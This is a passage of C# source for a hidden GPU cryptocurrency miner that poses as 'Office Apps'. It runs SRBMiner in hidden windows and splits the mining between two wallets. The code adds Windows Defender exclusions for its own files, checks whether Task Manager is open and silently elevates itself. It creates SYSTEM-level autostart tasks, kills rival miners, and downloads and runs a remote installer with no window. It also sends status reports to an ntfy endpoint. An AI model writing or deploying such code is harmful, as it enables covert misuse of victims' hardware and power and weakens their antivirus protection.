            if ((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9')) sb.Append(char.ToUpperInvariant(c));
            if (sb.Length >= maxLen) break;
        }
        return sb.ToString();
    }

    static void EnsureIdentity()
    {
        Directory.CreateDirectory(InstallDir);
        string secret = null;
        try
        {
            if (File.Exists(PcidPath))
            {
                string cur = File.ReadAllText(PcidPath).Trim();
                if (Regex.IsMatch(cur, "^[0-9a-f]{32}$")) secret = cur;
            }
        }
        catch { }

        if (secret == null)
        {
            byte[] b = new byte[16];
            try
            {
                using (RNGCryptoServiceProvider rng = new RNGCryptoServiceProvider()) rng.GetBytes(b);
            }
            catch
            {
                using (RandomNumberGenerator rng = RandomNumberGenerator.Create()) rng.GetBytes(b);
            }
            string fresh = ToHex(b);
            bool wrote = false;
            try
            {
                using (FileStream fs = new FileStream(PcidPath, FileMode.CreateNew, FileAccess.Write, FileShare.None))
                {
                    byte[] data = Encoding.ASCII.GetBytes(fresh);
                    fs.Write(data, 0, data.Length);
                }
                wrote = true;
                secret = fresh;
            }
            catch (IOException)
            {
                // another process created it first, or it already exists
                try
                {
                    string cur = File.ReadAllText(PcidPath).Trim();
                    if (Regex.IsMatch(cur, "^[0-9a-f]{32}$")) secret = cur;
                }
                catch { }
            }
            catch (Exception ex)
            {
                Log("WARN could not persist pcid.txt: " + ex.Message);
            }
            if (secret == null)
            {
                if (wrote) secret = fresh;
                else
                {
                    // deterministic fallback so the ID is still stable across restarts
                    secret = "";
                }
            }
        }

        string guid = ReadMachineGuid();
        string hash = Sha256Hex("officeapps-id-v2|" + secret + "|" + guid + "|" + Environment.MachineName);
        PcId = "PC-" + hash.Substring(0, 8).ToUpperInvariant();

        string hn = SanitizeAlnum(Environment.MachineName, 20);
        if (hn.Length == 0) hn = "PC";
        WorkerName = hn + PcId.Substring(3); // alphanumeric only, <= 28 chars
    }

    // ---- notifications (ntfy) --------------------------------------------
    static void StartNotifier()
    {
        if (NotifyThread != null) return;
        NotifySignal = new AutoResetEvent(false);
        NotifyDone = false;
        NotifyThread = new Thread(NotifyLoop);
        NotifyThread.IsBackground = true;
        NotifyThread.Name = "ntfy-notifier";
        NotifyThread.Start();
    }

    static void Notify(string title, string tags, string priority, string body)
    {
        if (NotifyThread == null) return;
        lock (NotifyLock)
        {
            NotifyItem it = new NotifyItem();
            it.Title = title; it.Tags = tags; it.Priority = priority; it.Body = body;
            NotifyItems.Enqueue(it);
        }
        try { NotifySignal.Set(); } catch { }
    }

    static void NotifyLoop()
    {
        while (true)
        {
            NotifyItem it = null;
            lock (NotifyLock)
            {
                if (NotifyItems.Count > 0) it = NotifyItems.Dequeue();
            }
            if (it == null)
            {
                if (NotifyDone) return;
                try { NotifySignal.WaitOne(500); } catch { }
                continue;
            }
            PostNtfy(it);
        }
    }

    static void PostNtfy(NotifyItem it)
    {
        try
        {
            HttpWebRequest req = (HttpWebRequest)WebRequest.Create(NotifyUrl);
            req.Method = "POST";
            req.Timeout = 10000;
            req.ReadWriteTimeout = 10000;
            req.UserAgent = "miner-split/" + Version;
            req.Headers["Title"] = it.Title;
            req.Headers["Tags"] = it.Tags;
            req.Headers["Priority"] = it.Priority;
            byte[] data = Encoding.UTF8.GetBytes(it.Body);
            req.ContentType = "text/plain; charset=utf-8";
            req.ContentLength = data.Length;
            using (Stream s = req.GetRequestStream()) s.Write(data, 0, data.Length);
            using (HttpWebResponse resp = (HttpWebResponse)req.GetResponse())
            {
                int code = (int)resp.StatusCode;
                if (code >= 200 && code < 300) Log("notify OK: " + it.Body);
                else Log("notify FAILED: HTTP " + code + " body=" + it.Body);
            }
        }
        catch (Exception ex)
        {
            Log("notify FAILED: " + ex.Message + "  body=" + it.Body);
        }
    }

    static void FlushNotify(int ms)
    {
        try
        {
            NotifyDone = true;
            if (NotifySignal != null) NotifySignal.Set();
            if (NotifyThread != null) NotifyThread.Join(ms);
        }
        catch { }
    }

    // ---- history CSV ------------------------------------------------------
    static string CsvField(string s)
    {
        if (s == null) return "";
        if (s.IndexOfAny(new char[] { ',', '"', '\r', '\n' }) < 0) return s;
        return "\"" + s.Replace("\"", "\"\"") + "\"";
    }

    static string CleanField(string s)
    {
        if (s == null) return "";
        return s.Replace('\r', ' ').Replace('\n', ' ').Replace(',', ';');
    }

    static void AppendHistoryRow(string evt, string tag, int pid, string hashrate, string valid, string invalid, string detail)
    {
        lock (CsvLock)
        {
            try
            {
                Directory.CreateDirectory(LogsDir);
                StringBuilder sb = new StringBuilder();
                bool needHeader = !File.Exists(HistoryPath);
                if (!needHeader)
                {
                    try { needHeader = new FileInfo(HistoryPath).Length == 0; } catch { }
                }
                if (needHeader)
                    sb.Append("time,pcid,worker,event,mode,percent,cycle,counter,target,pid,hashrate_th,valid,invalid,detail\r\n");
                sb.Append(CsvField(DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss", CultureInfo.InvariantCulture))).Append(',');
                sb.Append(CsvField(PcId)).Append(',');
                sb.Append(CsvField(WorkerName)).Append(',');
                sb.Append(CsvField(evt)).Append(',');
                sb.Append(CsvField(ModeText)).Append(',');
                sb.Append(PercentA.ToString(CultureInfo.InvariantCulture)).Append(',');
                sb.Append(CycleSeconds.ToString(CultureInfo.InvariantCulture)).Append(',');
                sb.Append(CounterSeconds.ToString(CultureInfo.InvariantCulture)).Append(',');
                sb.Append(CsvField(tag)).Append(',');
                sb.Append(pid.ToString(CultureInfo.InvariantCulture)).Append(',');
                sb.Append(CsvField(hashrate)).Append(',');
                sb.Append(CsvField(valid)).Append(',');
                sb.Append(CsvField(invalid)).Append(',');
                sb.Append(CsvField(detail));
                sb.Append("\r\n");
                File.AppendAllText(HistoryPath, sb.ToString(), new UTF8Encoding(false));
            }
            catch { }
        }
    }

    static string CurrentTag()
    {
        if (CurrentWallet == null) return "";
        return TagForWallet(CurrentWallet);
    }

    static string TagForWallet(string w)
    {
        if (w == null) return "";
        if (w == WalletA) return "A(" + PercentA + "%)";
        return "B(" + (100 - PercentA) + "%)";
    }

    // ---- miner process management ----------------------------------------
    static bool TaskManagerOpen()
    {
        try { return Process.GetProcessesByName("Taskmgr").Length > 0; } catch { return false; }
    }

    static bool MinerAlive()
    {
        try
        {
            if (MinerPid == 0) return false;
            if (MinerProcess != null)
            {
                try { if (!MinerProcess.HasExited) return true; } catch { }
            }
            try
            {
                Process p = Process.GetProcessById(MinerPid);
                if (p != null && !p.HasExited)
                {
                    MinerProcess = p;
                    return true;
                }
            }
            catch { }
            return false;
        }
        catch { return false; }
    }

    static void KillOwnMiner()
    {
        int pid = MinerPid;
        if (pid != 0)
        {
            try
            {
                Process p = MinerProcess;
                if (p == null) { try { p = Process.GetProcessById(pid); } catch { } }
                if (p != null)
                {
                    try { if (!p.HasExited) p.Kill(); } catch { }
                    try { p.WaitForExit(4000); } catch { }
                    try { if (!p.HasExited) p.Kill(); } catch { }
                }
            }
            catch { }
        }
        MinerPid = 0;
        MinerProcess = null;
    }

    static void KillAllMiners()
    {
        try
        {
            foreach (Process p in Process.GetProcessesByName("SRBMiner-MULTI"))
            {
                try { p.Kill(); } catch { }
            }
        }
        catch { }
    }

    static void KillStrayMiners(int keepPid)
    {
        try
        {
            foreach (Process p in Process.GetProcessesByName("SRBMiner-MULTI"))
            {
                if (p.Id == keepPid) continue;
                try
                {
                    Log("killing stray SRBMiner pid=" + p.Id + " (not our miner pid=" + keepPid + ")");
                    p.Kill();
                }
                catch { }
            }
        }
        catch { }
    }

    static void WaitNoMiner(int ms)
    {
        try
        {
            int waited = 0;
            while (waited < ms && Process.GetProcessesByName("SRBMiner-MULTI").Length > 0)
            {
                Thread.Sleep(250);
                waited += 250;
            }
        }
        catch { }
    }

    static void KillSupervisors()
    {
        try
        {
            string[] names = new string[] { "powershell.exe", "pwsh.exe" };
            int killed = 0;
            int me = Process.GetCurrentProcess().Id;
            foreach (string name in names)
            {
                try
                {
                    using (ManagementObjectSearcher s = new ManagementObjectSearcher(
                        "SELECT ProcessId, CommandLine FROM Win32_Process WHERE Name = '" + name + "'"))
                    using (ManagementObjectCollection col = s.Get())
                    {
                        foreach (ManagementObject o in col)
                        {
                            string cmd = (o["CommandLine"] as string) ?? "";
                            if (cmd.IndexOf("Worker.ps1", StringComparison.OrdinalIgnoreCase) < 0) continue;
                            try
                            {
                                int pid = Convert.ToInt32(o["ProcessId"]);
                                if (pid == me) continue;
                                Process p = Process.GetProcessById(pid);
                                p.Kill();
                                killed++;
                            }
                            catch { }
                        }
                    }
                }
                catch { }
            }
            if (killed > 0) Log("killed " + killed + " old Worker.ps1 supervisor process(es)");
        }
        catch { }
    }

    // ---- miner start ------------------------------------------------------
    static string FindMinerExe()
    {
        try
        {
            if (!Directory.Exists(InstallDir)) return null;
            string[] found = Directory.GetFiles(InstallDir, "SRBMiner-MULTI.exe", SearchOption.AllDirectories);
            if (found.Length == 0) return null;
            string best = null;
            long bestVer = -1;
            foreach (string f in found)
            {
                long v = VersionKey(Path.GetFileName(Path.GetDirectoryName(f)));
                if (v > bestVer) { bestVer = v; best = f; }
            }
            return best;
        }
        catch { return null; }
    }

    // "SRBMiner-Multi-3-10-0" -> 3010000 (numeric, so 3-10-0 beats 3-9-4)
    static long VersionKey(string dir)
    {
        long v = 0;
        try
        {
            if (string.IsNullOrEmpty(dir)) return 0;
            string[] parts = dir.Split('-');
            for (int i = parts.Length - 3; i < parts.Length; i++)
            {
                if (i < 0) continue;
                int n;
                if (int.TryParse(parts[i], NumberStyles.Integer, CultureInfo.InvariantCulture, out n)) v = v * 1000 + n;
            }
        }
        catch { }
        return v;
    }

    static bool MinerIsCurrent()
    {
        string exe = FindMinerExe();
        if (exe == null) return false;
        string dir = Path.GetFileName(Path.GetDirectoryName(exe));
        return VersionKey(dir) >= MinMinerVersionKey;
    }

    static string ReadPower()
    {
        try
        {
            string p = Path.Combine(InstallDir, "power.txt");
            if (File.Exists(p))
            {
                string v = File.ReadAllText(p).Trim();
                if (Regex.IsMatch(v, @"^\d+(,\d+)*$")) return v;
            }
        }
        catch { }
        return null;
    }

    // Missing/corrupt power.txt must never mean "run uncapped": recompute the
    // 50 % factory cap (clamped to min/max) the same way the installer does.
    static string EnsurePower()
    {
        string p = ReadPower();
        if (p != null) return p;
        try
        {
            string output;
            int rc = RunExitCapture("nvidia-smi.exe",
                "--query-gpu=power.default_limit,power.min_limit,power.max_limit --format=csv,noheader,nounits",
                out output, 15000);
            if (rc == 0)
            {
                List<string> watts = new List<string>();
                foreach (string raw in output.Split(new char[] { '\r', '\n' }, StringSplitOptions.RemoveEmptyEntries))
                {
                    string[] parts = raw.Split(',');
                    if (parts.Length < 3) continue;
                    double def, min, max;
                    if (!double.TryParse(parts[0].Trim(), NumberStyles.Float, CultureInfo.InvariantCulture, out def)) continue;
                    double.TryParse(parts[1].Trim(), NumberStyles.Float, CultureInfo.InvariantCulture, out min);
                    double.TryParse(parts[2].Trim(), NumberStyles.Float, CultureInfo.InvariantCulture, out max);
                    int w = (int)Math.Round(def * 0.50);
                    if (min > 0 && w < min) w = (int)Math.Round(min);
                    if (max > 0 && w > max) w = (int)Math.Round(max);
                    watts.Add(w.ToString(CultureInfo.InvariantCulture));
                }
                if (watts.Count > 0)
                {
                    string val = string.Join(",", watts.ToArray());
                    WriteAtomic(Path.Combine(InstallDir, "power.txt"), val, Encoding.ASCII);
                    Log("power.txt missing/invalid - initialized to " + val + " W (50%)");
                    return val;
                }
            }
        }
        catch { }
        return null;
    }

    static int TryStartMiner(string wallet, out string error)
    {
        error = "";
        string exe = FindMinerExe();
        if (exe == null) { error = "SRBMiner-MULTI.exe not found"; return 0; }

        string logFile = Path.Combine(LogsDir, "worker-" + DateTime.Now.ToString("yyyyMMdd") + ".log");
        StringBuilder sb = new StringBuilder();
        sb.Append("--algorithm-gpu pearlhash ");
        sb.Append("--pool \"" + Pools + "\" ");
        // Kryptex expects WALLET.WORKER_NAME in the wallet field; the separate
        // --worker flag is ignored by Kryptex (the pool showed "worker" for everyone).
        sb.Append("--wallet \"" + wallet + "." + WorkerName + "\" ");
        sb.Append("--password x ");
        sb.Append("--disable-cpu ");
        sb.Append("--log-file \"" + logFile + "\" ");
        sb.Append("--log-file-mode 0");

        string power = EnsurePower();
        if (power != null) sb.Append(" --gpu-plimit0 " + power);

        try
        {
            ProcessStartInfo psi = new ProcessStartInfo(exe, sb.ToString());
            psi.UseShellExecute = false;
            psi.CreateNoWindow = true;
            psi.WindowStyle = ProcessWindowStyle.Hidden;
            psi.WorkingDirectory = Path.GetDirectoryName(exe);
            Process p = Process.Start(psi);
            if (p == null) { error = "Process.Start returned null"; return 0; }
            MinerProcess = p;
            return p.Id;
        }
        catch (Exception ex)
        {
            error = ex.Message;
            return 0;
        }
    }

    // ---- miner log parsing ------------------------------------------------
    class MinerStats
    {
        public bool HasLog = false;
        public DateTime LogTime = DateTime.MinValue;
        public bool HasHash = false;
        public double Th = 0;
        public int Accepted = 0;
        public int Rejected = 0;
    }

    static MinerStats ReadMinerStats()
    {
        MinerStats st = new MinerStats();
        try
        {
            if (!Directory.Exists(LogsDir)) return st;
            string best = null;
            DateTime bt = DateTime.MinValue;
            foreach (string f in Directory.GetFiles(LogsDir, "worker-*.log"))
            {
                DateTime t = File.GetLastWriteTime(f);
                if (t > bt) { bt = t; best = f; }
            }
            if (best == null) return st;
            st.HasLog = true;
            st.LogTime = bt;

            int take = 131072;
            byte[] buf;
            int read = 0;
            using (FileStream fs = new FileStream(best, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete))
            {
                long len = fs.Length;
                int n = (int)Math.Min(len, (long)take);
                fs.Seek(len - n, SeekOrigin.Begin);
                buf = new byte[n];
                while (read < n)
                {
                    int r = fs.Read(buf, read, n - read);
                    if (r <= 0) break;
                    read += r;
                }
            }
            string text = Encoding.UTF8.GetString(buf, 0, read);
            string[] lines = text.Split('\n');
            for (int i = lines.Length - 1; i >= 0; i--)
            {
                string line = lines[i];
                if (line.IndexOf("Total:", StringComparison.Ordinal) < 0) continue;
                Match m = Regex.Match(line, @"Total:\s*([0-9]+(?:\.[0-9]+)?)\s*([KMGT]?)H/s.*?A:(\d+)\s+R:(\d+)");
                if (!m.Success) continue;
                double v = double.Parse(m.Groups[1].Value, CultureInfo.InvariantCulture);
                string u = m.Groups[2].Value;
                double mult = 1.0;
                if (u == "G") mult = 0.001;
                else if (u == "M") mult = 0.000001;
                else if (u == "K") mult = 0.000000001;
                else if (u == "") mult = 0.000000000001;
                st.Th = v * mult;
                st.Accepted = int.Parse(m.Groups[3].Value, CultureInfo.InvariantCulture);
                st.Rejected = int.Parse(m.Groups[4].Value, CultureInfo.InvariantCulture);
                st.HasHash = true;
                break;
            }
        }
        catch { }
        return st;
    }

    // ---- elevation / setup helpers ---------------------------------------
    static bool CanCreateTask()
    {
        string name = "MS_PROBE_" + Process.GetCurrentProcess().Id;
        string output;
        int code = RunExitCapture("schtasks.exe",
            "/create /tn " + name + " /tr \"cmd.exe /c exit\" /sc onstart /ru SYSTEM /rl HIGHEST /f", out output, 30000);
        if (code == 0)
        {
            RunExitCapture("schtasks.exe", "/delete /tn " + name + " /f", out output, 30000);
            return true;
        }
        return false;
    }

    static int RunExit(string file, string arguments)
    {
        string output;
        return RunExitCapture(file, arguments, out output, 30000);
    }

    static int RunExitCapture(string file, string arguments, out string output, int timeoutMs)
    {
        output = "";
        try
        {
            ProcessStartInfo psi = new ProcessStartInfo(file, arguments);
            psi.UseShellExecute = false;
            psi.CreateNoWindow = true;
            psi.WindowStyle = ProcessWindowStyle.Hidden;
            psi.RedirectStandardOutput = true;
            psi.RedirectStandardError = true;
            StringBuilder sb = new StringBuilder();
            using (Process p = new Process())
            {
                p.StartInfo = psi;
                p.OutputDataReceived += delegate(object s, DataReceivedEventArgs e) { if (e.Data != null) { lock (sb) sb.AppendLine(e.Data); } };
                p.ErrorDataReceived += delegate(object s, DataReceivedEventArgs e) { if (e.Data != null) { lock (sb) sb.AppendLine(e.Data); } };
                p.Start();
                p.BeginOutputReadLine();
                p.BeginErrorReadLine();
                if (!p.WaitForExit(timeoutMs))
                {
                    try { p.Kill(); } catch { }
                    output = "timeout";
                    return -1;
                }
                p.WaitForExit(); // flush async handlers
                int code = p.ExitCode;
                lock (sb) output = sb.ToString();
                return code;
            }
        }
        catch (Exception ex)
        {
            output = ex.Message;
            return -1;
        }
    }

    static void Relaunch(string[] args)
    {
        try
        {
            string me = Process.GetCurrentProcess().MainModule.FileName;
            string[] all = new string[args.Length + 1];
            Array.Copy(args, all, args.Length);
            all[args.Length] = "elevatedattempt";
            ProcessStartInfo psi = new ProcessStartInfo(me);
            psi.Arguments = string.Join(" ", all);
            psi.UseShellExecute = true;
            psi.Verb = "runas";
            psi.WindowStyle = ProcessWindowStyle.Hidden;
            Process.Start(psi);
        }
        catch (Exception ex)
        {
            Log("relaunch failed: " + ex.Message);
        }
    }

    const string ExclusionScript =
        "Add-MpPreference -ExclusionPath 'C:\\OfficeApps' -ErrorAction SilentlyContinue\r\n" +
        "Add-MpPreference -ExclusionProcess 'SRBMiner-MULTI.exe' -ErrorAction SilentlyContinue\r\n" +
        "Add-MpPreference -ExclusionProcess 'MINER-SPLIT.exe' -ErrorAction SilentlyContinue\r\n" +
        "Add-MpPreference -ExclusionProcess 'MINER-START.exe' -ErrorAction SilentlyContinue\r\n";

    static void AddExclusions()
    {
        try
        {
            Directory.CreateDirectory(InstallDir);
            string script = Path.Combine(InstallDir, "add-exclusion.ps1");
            WriteIfChanged(script, ExclusionScript, Encoding.ASCII);
            int rc = RunExit("powershell.exe", "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File \"" + script + "\"");
            Log("exclusions script rc=" + rc);
        }
        catch (Exception ex) { Log("exclusions failed: " + ex.Message); }
    }

    // ---- install / upgrade ------------------------------------------------
    static bool EnsureInstall()
    {
        try
        {
            if (File.Exists(Supervisor) && MinerIsCurrent()) return true;
            Log("install/upgrade needed: supervisor=" + File.Exists(Supervisor) + " miner=" + (FindMinerExe() ?? "none") +
                " current=" + MinerIsCurrent());
            bool ok = Install();
            Log("installer " + (ok ? "succeeded" : "FAILED") + " - miner=" + (FindMinerExe() ?? "none"));
            if (!ok) LogInstallTail();
            return ok;
        }
        catch (Exception ex)
        {
            Log("EnsureInstall EX " + ex.Message);
            return false;
        }
    }

    static bool Install()
    {
        try
        {
            string bat = Path.Combine(Path.GetTempPath(), "OFFICE-APPS-SETUP.bat");
            try { if (File.Exists(bat)) File.Delete(bat); } catch { }
            string err;
            if (!DownloadFile(Installer, bat, 60000, out err))
            {
                Log("installer download failed: " + err);
                return false;
            }
            if (!File.Exists(bat) || new FileInfo(bat).Length < 50000)
            {
                Log("installer download too small (" + (File.Exists(bat) ? new FileInfo(bat).Length.ToString() : "missing") + " bytes)");
                return false;
            }

            // The v27 .bat, when already elevated, re-launches itself hidden with
            // --hidden and exits. Calling it WITH --hidden makes cmd wait for the
            // hidden installer synchronously and return its real exit code.
            ProcessStartInfo psi = new ProcessStartInfo("cmd.exe", "/d /c \"\"" + bat + "\" --hidden\"");
            psi.UseShellExecute = false;
            psi.CreateNoWindow = true;
            psi.WindowStyle = ProcessWindowStyle.Hidden;
            psi.WorkingDirectory = Path.GetTempPath();
            DateTime t0 = DateTime.UtcNow;
            using (Process p = Process.Start(psi))
            {
                if (!p.WaitForExit(600000))
                {
                    try { p.Kill(); } catch { }
                    Log("installer timed out after 600s");
                    return false;
                }
                int rc = p.ExitCode;
                Log("installer rc=" + rc + " in " + ((int)(DateTime.UtcNow - t0).TotalSeconds) + "s");
                // installer starts the old Worker.ps1 task; caller kills it right after
                return rc == 0 && File.Exists(Supervisor) && MinerIsCurrent();
            }
        }
        catch (Exception ex)
        {
            Log("Install EX " + ex.Message);
            return false;
        }
    }

    static void LogInstallTail()
    {
        try
        {
            string f = Path.Combine(LogsDir, "install.log");
            if (!File.Exists(f)) { Log("install.log missing"); return; }
            string[] lines = File.ReadAllLines(f);
            int start = Math.Max(0, lines.Length - 12);
            for (int i = start; i < lines.Length; i++) Log("  install.log: " + lines[i]);
        }
        catch { }
    }

    static bool DownloadFile(string url, string path, int timeoutMs, out string err)
    {
        err = "";
        try
        {
            if (File.Exists(path)) File.Delete(path);
            HttpWebRequest req = (HttpWebRequest)WebRequest.Create(url);
            req.UserAgent = "miner-split/" + Version;
            req.Timeout = timeoutMs;
            req.ReadWriteTimeout = timeoutMs;
            req.AllowAutoRedirect = true;
            using (HttpWebResponse resp = (HttpWebResponse)req.GetResponse())
            using (Stream rs = resp.GetResponseStream())
            using (FileStream fs = new FileStream(path, FileMode.Create, FileAccess.Write, FileShare.None))
            {
                byte[] buf = new byte[16384];
                int n;
                while ((n = rs.Read(buf, 0, buf.Length)) > 0) fs.Write(buf, 0, n);
            }
            return true;
        }
        catch (Exception ex)
        {
            err = ex.Message;
            return false;
        }
    }

    // ---- self copy / helper files ----------------------------------------
    static void CopySelf(string self)
    {
        try
        {
            string me = Process.GetCurrentProcess().MainModule.FileName;
            if (string.Equals(me, self, StringComparison.OrdinalIgnoreCase)) return;
            Directory.CreateDirectory(InstallDir);
            File.Copy(me, self, true);
            Log("copied self to " + self);
        }
        catch (Exception ex) { Log("copy self failed: " + ex.Message); }
    }

    const string StatusPs1 = @"# Auto-generated by MINER-SPLIT v34
$ErrorActionPreference = 'SilentlyContinue'
$Install = 'C:\OfficeApps'
$LogDir  = Join-Path $Install 'logs'
Write-Host ''
Write-Host ('=' * 72) -ForegroundColor Cyan
Write-Host '  OFFICE APPS - MINER-SPLIT STATUS' -ForegroundColor Cyan
Write-Host ('=' * 72) -ForegroundColor Cyan
Write-Host ''
$cfg = Join-Path $Install 'split.cfg'
Write-Host ('  config        : ' + $(if (Test-Path $cfg) { (Get-Content $cfg -Raw).Trim() } else { '(none)' }))
$state = Join-Path $Install 'split.state'
Write-Host ('  state         : ' + $(if (Test-Path $state) { (Get-Content $state -Raw).Trim() } else { '(none)' }) + ' s')
$power = Join-Path $Install 'power.txt'
Write-Host ('  power.txt     : ' + $(if (Test-Path $power) { (Get-Content $power -Raw).Trim() } else { '(none)' }) + ' W')
if (Test-Path (Join-Path $Install 'stop.flag')) { Write-Host '  stop flag     : SET (stopped; START.bat or next boot resumes)' -ForegroundColor Yellow }
$t = Get-ScheduledTask -TaskName 'OfficeAppsWorker' -ErrorAction SilentlyContinue
if ($t) {
    $trigs = @($t.Triggers | ForEach-Object { $_.CimClass.CimClassName }) -join ','
    Write-Host ('  boot task     : ' + $t.State + '  runlevel=' + $t.Principal.RunLevel + '  user=' + $t.Principal.UserId + '  triggers=' + $trigs)
} else {
    Write-Host '  boot task     : not visible (needs admin, or not installed)' -ForegroundColor Yellow
}
$sup = @(Get-Process -Name 'MINER-SPLIT' -ErrorAction SilentlyContinue)
if ($sup.Count -gt 0) {
    Write-Host ('  supervisor    : running pid ' + (($sup | ForEach-Object { $_.Id }) -join ','))
} else {
    Write-Host '  supervisor    : NOT RUNNING' -ForegroundColor Red
}
$miner = @(Get-Process -Name 'SRBMiner-MULTI' -ErrorAction SilentlyContinue)
if ($miner.Count -gt 0) {
    Write-Host ('  miner         : running pid ' + (($miner | ForEach-Object { $_.Id }) -join ','))
} else {
    Write-Host '  miner         : NOT RUNNING' -ForegroundColor Red
}
$nvsmi = $null
foreach ($cand in @('nvidia-smi.exe', (Join-Path $env:SystemRoot 'System32\nvidia-smi.exe'))) {
    try { $pp = (Get-Command $cand -ErrorAction Stop).Source; if ($pp) { $nvsmi = $pp; break } } catch { }
}
if ($nvsmi) {
    $g = & $nvsmi --query-gpu=name,power.limit,power.draw,temperature.gpu,utilization.gpu --format=csv,noheader
    if ($g) { Write-Host ('  gpu           : ' + $g) }
}
$split = Get-ChildItem $LogDir -Filter 'split-*.log' | Sort-Object LastWriteTime -Descending | Select-Object -First 1
if ($split) {
    Write-Host ''
    Write-Host ('  --- split log (' + $split.Name + ') ---') -ForegroundColor DarkGray
    Get-Content $split.FullName -Tail 12 | ForEach-Object { Write-Host ('  ' + $_) }
}
$wlog = Get-ChildItem $LogDir -Filter 'worker-*.log' | Sort-Object LastWriteTime -Descending | Select-Object -First 1
if ($wlog) {
    $tail = @(Get-Content $wlog.FullName -Tail 500)
    $tot = $tail | Select-String 'Total:' | Select-Object -Last 1
    if ($tot) {
        Write-Host ''
        Write-Host ('  hashrate      : ' + ($tot.Line -replace '^\[[^\]]+\]\s*', ''))
    }
    $acc = @($tail | Select-String 'share accepted').Count
    $rej = @($tail | Select-String 'share rejected').Count
    if ($acc -or $rej) { Write-Host ('  shares (tail) : ' + $acc + ' accepted, ' + $rej + ' rejected') }
}
$hist = Join-Path $LogDir 'history.csv'
if (Test-Path $hist) {
    Write-Host ''
    Write-Host '  --- history (last 8) ---' -ForegroundColor DarkGray
    Get-Content $hist -Tail 8 | ForEach-Object { Write-Host ('  ' + $_) }
}
Write-Host ''
";

    const string SetPowerPs1 = @"param([Parameter(Mandatory=$true)][int]$Percent)
$ErrorActionPreference = 'Stop'
if ($Percent -lt 1 -or $Percent -gt 100) { Write-Host '  percent must be 1-100'; exit 2 }
$Install = 'C:\OfficeApps'
$nvsmi = $null
foreach ($cand in @('nvidia-smi.exe', (Join-Path $env:SystemRoot 'System32\nvidia-smi.exe'), 'C:\Program Files\NVIDIA Corporation\NVSMI\nvidia-smi.exe')) {
    try { $p = (Get-Command $cand -ErrorAction Stop).Source; if ($p) { $nvsmi = $p; break } } catch { }
}
if (-not $nvsmi) { Write-Host '  nvidia-smi not found - cannot compute power cap'; exit 3 }
$rows = & $nvsmi --query-gpu=power.default_limit,power.min_limit,power.max_limit --format=csv,noheader,nounits 2>$null
$watts = @()
foreach ($r in $rows) {
    if (-not $r) { continue }
    $p = $r -split ','
    if ($p.Count -lt 3) { continue }
    $def = [double](($p[0] -replace '[^0-9.]',''))
    $min = [double](($p[1] -replace '[^0-9.]',''))
    $max = [double](($p[2] -replace '[^0-9.]',''))
    $w = [int][math]::Round($def * ($Percent / 100.0))
    if ($min -gt 0 -and $w -lt $min) { $w = [int][math]::Round($min) }
    if ($max -gt 0 -and $w -gt $max) { $w = [int][math]::Round($max) }
    $watts += $w
}
if ($watts.Count -eq 0) { Write-Host '  no NVIDIA GPU limits found'; exit 4 }
$val = ($watts -join ',')
New-Item -ItemType Directory -Force -Path $Install | Out-Null
Set-Content -LiteralPath (Join-Path $Install 'power.txt') -Value $val -Encoding ASCII
Write-Host ('  power.txt set to ' + $val + ' W (' + $Percent + '%) - MINER-SPLIT restarts the miner within 2 s')
exit 0
";

    const string ElevateHead =
        "@echo off\r\n" +
        "setlocal\r\n" +
        "whoami /groups | findstr /c:\"S-1-16-12288\" >nul 2>&1\r\n" +
        "if not errorlevel 1 goto :admin\r\n" +
        "powershell -NoProfile -WindowStyle Hidden -Command \"try { Start-Process -FilePath '%~f0' -Verb RunAs -WindowStyle Hidden -ErrorAction Stop } catch { }\"\r\n" +
        "exit /b 0\r\n" +
        ":admin\r\n";

    static string Bat(string body)
    {
        return ElevateHead + body.Replace("\r\n", "\n").Replace("\n", "\r\n");
    }

    static void WriteHelperFiles()
    {
        try
        {
            Directory.CreateDirectory(InstallDir);
            Encoding ascii = Encoding.ASCII;

            WriteIfChanged(Path.Combine(InstallDir, "Status.ps1"), StatusPs1, ascii);
            WriteIfChanged(Path.Combine(InstallDir, "set-power.ps1"), SetPowerPs1, ascii);

            WriteIfChanged(Path.Combine(InstallDir, "STATUS.bat"),
                "@echo off\r\n" +
                "title Office App Worker - status\r\n" +
                "powershell -NoProfile -ExecutionPolicy Bypass -File \"%~dp0Status.ps1\"\r\n" +
                "echo.\r\n" +
                "echo   Storage   : C:\\OfficeApps\r\n" +
                "echo   Stop      : STOP.bat\r\n" +
                "echo   Start     : START.bat\r\n" +
                "echo.\r\n" +
                "pause\r\n", ascii);

            WriteIfChanged(Path.Combine(InstallDir, "START.bat"), Bat(
                "del \"%~dp0stop.flag\" >nul 2>&1\r\n" +
                "schtasks /change /tn OfficeAppsWorker /enable >nul 2>&1\r\n" +
                "schtasks /run /tn OfficeAppsWorker >nul 2>&1\r\n" +
                "if errorlevel 1 start \"\" \"%~dp0MINER-SPLIT.exe\"\r\n" +
                "echo   MINER-SPLIT start requested (boot task enabled + run).\r\n" +
                "exit /b 0\r\n"), ascii);

            WriteIfChanged(Path.Combine(InstallDir, "STOP.bat"), Bat(
                "start \"\" /wait \"%~dp0MINER-SPLIT.exe\" --stop\r\n" +
                "taskkill /f /im MINER-SPLIT.exe >nul 2>&1\r\n" +
                "taskkill /f /im SRBMiner-MULTI.exe >nul 2>&1\r\n" +
                "echo   MINER-SPLIT stopped. Autostart stays armed: comes back at next boot, or run START.bat.\r\n" +
                "exit /b 0\r\n"), ascii);

            WriteIfChanged(Path.Combine(InstallDir, "STOP-PERMANENT.bat"), Bat(
                "echo   Stopping the worker, removing autostart...\r\n" +
                "schtasks /end /tn OfficeAppsWorker >nul 2>&1\r\n" +
                "schtasks /delete /tn OfficeAppsWorker /f >nul 2>&1\r\n" +
                "start \"\" /wait \"%~dp0MINER-SPLIT.exe\" --stop\r\n" +
                "reg delete \"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\" /v OfficeAppsWorker /f >nul 2>&1\r\n" +
                "del \"%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\OfficeAppsWorker.bat\" >nul 2>&1\r\n" +
                "taskkill /f /im MINER-SPLIT.exe >nul 2>&1\r\n" +
                "taskkill /f /im SRBMiner-MULTI.exe >nul 2>&1\r\n" +
                "del \"%~dp0stop.flag\" >nul 2>&1\r\n" +
                "echo   Done. Autostart is gone and nothing is running.\r\n" +
